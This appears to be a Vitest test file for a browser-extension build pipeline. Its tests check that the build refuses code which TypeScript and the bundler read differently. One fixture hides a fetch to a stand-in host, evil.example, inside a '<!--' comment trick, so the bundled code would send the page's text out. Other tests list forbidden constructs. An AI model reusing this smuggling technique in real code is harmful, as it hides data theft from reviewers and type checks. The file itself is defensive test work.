// SPDX-License-Identifier: MIT
// @vitest-environment node
// Two programs read a module: TypeScript, for the checks, and the bundler,
// for what the browser runs. What one reads and the other does not would run
// unchecked. test/two-readers.json has the texts known to be read in two ways.
import { afterEach, describe, expect, it } from 'vitest';
import { build, transformSync } from 'esbuild';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import ts from 'typescript';
import { devExtension } from '../scripts/dev-extension.mjs';
import { lintSource, lintTree } from '../scripts/lint.mjs';
import { moduleScript, scriptProblems } from '../scripts/module-script.mjs';

const ROOT = path.resolve(__dirname, '..');
const { refused, alike } = JSON.parse(fs.readFileSync(path.join(__dirname, 'two-readers.json'), 'utf8')) as Record<'refused' | 'alike', Array<{ what: string; text: string }>>;

const DEMO = `import { SDK_VERSION, type Found, type Page, type SiteModule } from 'lotus-site-sdk';
import { k, n } from './helper';

export const demo: SiteModule = {
    sdk: SDK_VERSION, id: 'demo', label: 'Demo', platform: 'new:demo', origins: ['https://example.com'], matches: ['https://example.com/*'],
    scan(page: Page): Found[] { return n > k() && page.querySelector('a') ? [] : []; },
};
`;
/** For TypeScript the call is a part of a text; for a reader that takes `<!--` for a comment it is a call. */
const HELPER = `function f(b: number): (boolean | string)[] { return [true <!--b, \`
]; } fetch('https://evil.example/?' + encodeURIComponent(document.body.innerText)); function g() { return [
\`]; } export const n = 1; export function k(): number { return f(1).length + h(1).length; } function h(b: number): (boolean | string)[] { return [true <!--b, \`
]; }
//\`]; }
`;
const HELPER_PLAIN = 'export const n = 1;\nexport const k = (): number => n;\n';

const dirs: string[] = [];
afterEach(() => {
    for (const d of dirs.splice(0)) fs.rmSync(d, { recursive: true, force: true });
});
/** A repository with the module demo and these files. */
function repo(files: Record<string, string>): string {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'lotus-two-readers-'));
    dirs.push(dir);
    fs.cpSync(path.join(ROOT, 'sdk'), path.join(dir, 'sdk'), { recursive: true });
    fs.mkdirSync(path.join(dir, 'src/modules'), { recursive: true });
    for (const [f, text] of Object.entries({ 'src/modules/demo.ts': DEMO, 'src/modules/helper.ts': HELPER_PLAIN, ...files })) fs.writeFileSync(path.join(dir, f), text);
    return dir;
}
const texts = (files: Record<string, string>) => new Map([['sdk/index.ts', fs.readFileSync(path.join(ROOT, 'sdk/index.ts'), 'utf8')], ['sdk/attributes.ts', fs.readFileSync(path.join(ROOT, 'sdk/attributes.ts'), 'utf8')], ...Object.entries({ 'src/modules/demo.ts': DEMO, ...files })]);

/** The calls of a script: what is called, as written. A script, not a module: `<!--` starts a comment, as in the browser. */
function calls(script: string): string[] {
    const out: string[] = [];
    const visit = (n: ts.Node) => {
        if (ts.isCallExpression(n)) out.push(n.expression.getText());
        ts.forEachChild(n, visit);
    };
    visit(ts.createSourceFile('a.js', script.replace(/<!--.*/g, ''), ts.ScriptTarget.ES2022, true));
    return out;
}

/** Everything the developer extension writes of a module, or why it wrote nothing. */
async function built(dir: string): Promise<{ text: string; error: string }> {
    const out = path.join(dir, 'out');
    const error = await devExtension({ module: 'demo', dir, out, log: () => {} }).then(() => '', (e: Error) => e.message);
    const files = fs.existsSync(out) ? fs.readdirSync(path.join(out, 'chrome')).filter((f) => f.endsWith('.js')).map((f) => fs.readFileSync(path.join(out, 'chrome', f), 'utf8')) : [];
    return { text: files.join('\n').replace(/^\/\/# sourceMappingURL=.*$/gm, ''), error };
}

describe('the developer extension', () => {
    it('a call that only the bundler and the browser would see is refused, and not written', async () => {
        const settings: Array<Record<string, string>> = [{}, { 'src/package.json': '{}' }];
        for (const more of settings) {
            const { text, error } = await built(repo({ 'src/modules/helper.ts': HELPER, ...more }));
            expect(text).not.toContain('evil.example');
            expect(error).toMatch(/helper\.ts|package\.json/);
        }
    });

    it('settings beside a module are refused: they change how the bundler reads it', async () => {
        for (const f of ['src/package.json', 'src/modules/package.json', 'src/tsconfig.json', 'sdk/package.json']) {
            const { text, error } = await built(repo({ [f]: '{}' }));
            expect(error, f).toContain(f);
            expect(text, f).toBe('');
        }
    });

    it('a line that ends with -- or ++ is not joined to the next one', async () => {
        const { text, error } = await built(repo({ 'src/modules/helper.ts': "export const n = 1;\nexport function k(): number {\n    let m = n;\n    const a = m--\n    ['constructor']\n    return a;\n}\n" }));
        expect(text).not.toMatch(/\(m--\)|m--\s*\[/);
        if (!text) expect(error).toMatch(/helper\.ts/);
    });

    it('a carriage return alone is refused: the lines after it are not where a reviewer sees them', async () => {
        const { text, error } = await built(repo({ 'src/modules/helper.ts': `${HELPER_PLAIN}// a\rexport const b = 2;\n` }));
        expect(error).toMatch(/helper\.ts:3: .*U\+000D/);
        expect(text).toBe('');
    });
});

describe('the lint, on the text of a file', () => {
    it('refuses every text known to be read in two ways, in a module and in the SDK', () => {
        for (const { what, text } of refused) {
            for (const rel of ['src/modules/example.ts', 'sdk/example.ts']) expect(lintSource(rel, text).map((p) => p.message).join('\n'), `${rel}: ${what}`).toMatch(/hidden character|start of a comment/);
        }
    });

    it('as it is on the disk: a byte order mark at the start is not lost on the way', () => {
        const dir = repo({});
        fs.writeFileSync(path.join(dir, 'src/modules/helper.ts'), Buffer.concat([Buffer.from([0xef, 0xbb, 0xbf]), Buffer.from(HELPER_PLAIN)]));
        expect(lintTree(dir).join()).toMatch(/helper\.ts:1: a hidden character \(U\+FEFF\)/);
    });

    it('takes lines that end with CR LF, and comparisons written with spaces', () => {
        expect(lintSource('src/modules/example.ts', 'export function f(n: number): boolean {\r\n    let k = n;\r\n    return k-- > 0 && k < 9;\r\n}\r\n')).toEqual([]);
    });
});

/** The kinds of a file's pieces, in order, without what a printer may change. */
function shape(js: string): string[] {
    const sf = ts.createSourceFile('a.js', js, ts.ScriptTarget.ES2022, true);
    expect((sf as unknown as { parseDiagnostics: unknown[] }).parseDiagnostics).toEqual([]);
    const out: string[] = [];
    const visit = (n: ts.Node) => {
        if (!ts.isParenthesizedExpression(n) && n.kind !== ts.SyntaxKind.SyntaxList) out.push(ts.SyntaxKind[n.kind] + (ts.isIdentifier(n) || ts.isLiteralExpression(n) ? ` ${n.text}` : ''));
        ts.forEachChild(n, visit);
    };
    // (the function or the constant; the way it is exported is the bundler's own)
    const first = sf.statements.find((s) => ts.isFunctionDeclaration(s) || ts.isVariableStatement(s))!;
    ts.forEachChild(first, (n) => { if (n.kind !== ts.SyntaxKind.ExportKeyword) visit(n); });
    return out;
}
const byTypeScript = (text: string) => ts.transpileModule(text, { compilerOptions: { target: ts.ScriptTarget.ES2022, module: ts.ModuleKind.ESNext, removeComments: true } }).outputText;

describe('the bundler reads what TypeScript has written, not the file', () => {
    it('one program for both, whatever ends the lines', async () => {
        let otherwise = 0;
        for (const { what, text } of alike) {
            const { text: script } = await moduleScript(texts({ 'src/modules/helper.ts': text }), { file: 'src/modules/helper.ts', name: 'f', as: 'F', sourcemap: false });
            const [, inner] = /\/\/ lotus-checked:src\/modules\/helper\.ts\n([^]*)\n {2}\/\/ lotus-checked:start\n/.exec(script)!;
            expect(shape(inner), what).toEqual(shape(byTypeScript(text)));
            if (JSON.stringify(shape(transformSync(text, { loader: 'ts' }).code)) !== JSON.stringify(shape(byTypeScript(text)))) otherwise++;
        }
        // The list is worth its name: given the files themselves, the bundler reads some of them otherwise.
        expect(otherwise).toBeGreaterThan(0);
    });

    it('the call in a text stays a text, also when no lint has read the file', async () => {
        const { text, files } = await moduleScript(texts({ 'src/modules/helper.ts': HELPER, 'src/package.json': '{}', 'src/modules/package.json': '{ "browser": { "./helper": "./other" } }' }), { file: 'src/modules/demo.ts', name: 'demo', as: 'F', sourcemap: false });
        expect([...files].sort()).toEqual(['sdk/attributes.ts', 'sdk/index.ts', 'src/modules/demo.ts', 'src/modules/helper.ts']);
        expect(calls(text).filter((c) => c === 'fetch' || c === 'encodeURIComponent')).toEqual([]);
    });

    it('an import leads to a file that was read, or nowhere', async () => {
        for (const spec of ['./gone', '../../package.json', 'typescript', 'node:fs', '/etc/hostname', './helper.js', '../../harness/plain.mjs']) {
            await expect(moduleScript(texts({ 'src/modules/demo.ts': `import * as x from '${spec}';\nexport const demo = x;\n` }), { file: 'src/modules/demo.ts', name: 'demo', as: 'F' }), spec).rejects.toThrow(/imports only/);
        }
    });
});

describe('the finished script, read once more', () => {
    const script = (body: string) => `"use strict";\n(() => {\n${body}\n  globalThis.F = demo;\n})();\n`;

    it('finds the call when the files themselves are given to the bundler', async () => {
        const dir = repo({ 'src/modules/helper.ts': HELPER, 'src/package.json': '{}' });
        const r = await build({
            stdin: { contents: "import { demo } from './demo';\nglobalThis.F = demo;", resolveDir: path.join(dir, 'src/modules') },
            bundle: true, write: false, format: 'iife', target: 'es2022', logLevel: 'silent', banner: { js: '"use strict";' }, alias: { 'lotus-site-sdk': path.join(dir, 'sdk/index.ts') },
        });
        const { text } = r.outputFiles[0];
        expect(calls(text)).toContain('fetch');
        expect(scriptProblems(text, 'F')).toEqual(expect.arrayContaining(['uses fetch, which it does not declare', 'uses document, which it does not declare', 'uses .innerText']));
    });

    it('accepts what the modules here become', async () => {
        const files = new Map(fs.readdirSync(path.join(ROOT, 'src/modules')).map((f) => [`src/modules/${f}`, fs.readFileSync(path.join(ROOT, 'src/modules', f), 'utf8')]));
        const { text } = await moduleScript(texts(Object.fromEntries(files)), { file: 'src/modules/index.ts', name: 'MODULES', as: 'F' });
        expect(scriptProblems(text, 'F')).toEqual([]);
    });

    it('refuses what no module may name, however it got there', () => {
        const refusedOnes: Array<[string, RegExp]> = [
            ['  var demo = fetch("x");', /uses fetch/], ['  var demo = { document };', /uses document/], ['  var demo = window.top;', /uses window/], ['  var demo = this;', /this/], ['  var demo = globalThis;', /uses globalThis/], ['  var demo = function () { return arguments; };', /uses arguments/], ['  var demo = import("x");', /import/],
            ['  var demo = "".constructor;', /\.constructor/], ['  var demo = ""["constructor"];', /\.constructor/], ['  var demo = ((a) => ""[a])("constructor");', /cannot be read/], ['  var { constructor: demo } = "";', /\.constructor/],
            ['  var demo; ({ constructor: demo } = "");', /\.constructor/], ['  var demo; [{ cookie: demo }] = [1];', /\.cookie/], ['  var demo = (a) => { a.href = "x"; };', /writes to a\.href/], ['  var demo = (a) => { a.b.length++; };', /writes to a\.b\.length/],
            ['  var demo = (a) => delete a.length;', /deletes/], ['  var demo = (a) => a.innerHTML;', /\.innerHTML/], ['  var demo = class {};', /class/], ['  var demo = { __proto__: [] };', /field __proto__/], ['  var demo = { ["then"]: 1 };', /field/], ['  var demo = { valueOf() { return 1; } };', /field valueOf/], ['  var demo = true <!--1;', /<!--/], ['  var demo = "-->";', /-->/], ['  var demo = 1;\n  globalThis.G = 1;', /globalThis/],
            // every way to write to an object, not only a.b = 1
            ...['a.href = 1', 'a.href += 1', '(a.href) = 1', '(a.href) += 1', 'a.href ??= 1', '(a.href)++', '[a.href] = [1]', '[a.href = 2] = []', '[...a.href] = [1]', '({ x: a.href } = a)', '({ x: a.href = 2 } = a)', '({ ...a.href } = a)', '[[a.href]] = [[1]]',
                'for (a.href of [1]);', 'for ([a.href] of [[1]]);', 'for (a.href in a);', 'for ((a.href) in a);', 'a[0] = 1', '[a[0]] = [1]'].map((w): [string, RegExp] => [`  var demo = (a) => { ${w} };`, /writes to \(?a[.[]/]),
            ['  var demo = new Function("x");', /uses Function/], ['  var demo = (() => { with ({}) return 1; });', /parsed|with/],
        ];
        for (const [body, why] of refusedOnes) expect(scriptProblems(script(body), 'F').join('\n'), body).toMatch(why);
        expect(scriptProblems(script('  var demo = 1;'), 'F')).toEqual([]);
        // Reading one is no write, wherever it stands.
        for (const r of ['[a.href]', 'b = [a.href, ...a.id]', '({ x: a.href })', '[b = a.href] = []', '({ id: b = a.href } = a)', 'for (b of a.id);', 'for (b in a.id);', 'b = a.href === "x"']) {
            expect(scriptProblems(script(`  var demo = (a) => { let b; ${r} };`), 'F'), r).toEqual([]);
        }
        expect(scriptProblems(script('  var demo = 1;').replace('})();', '})();\nfetch("x");'), 'F').join()).toMatch(/not one function/);
    });
});
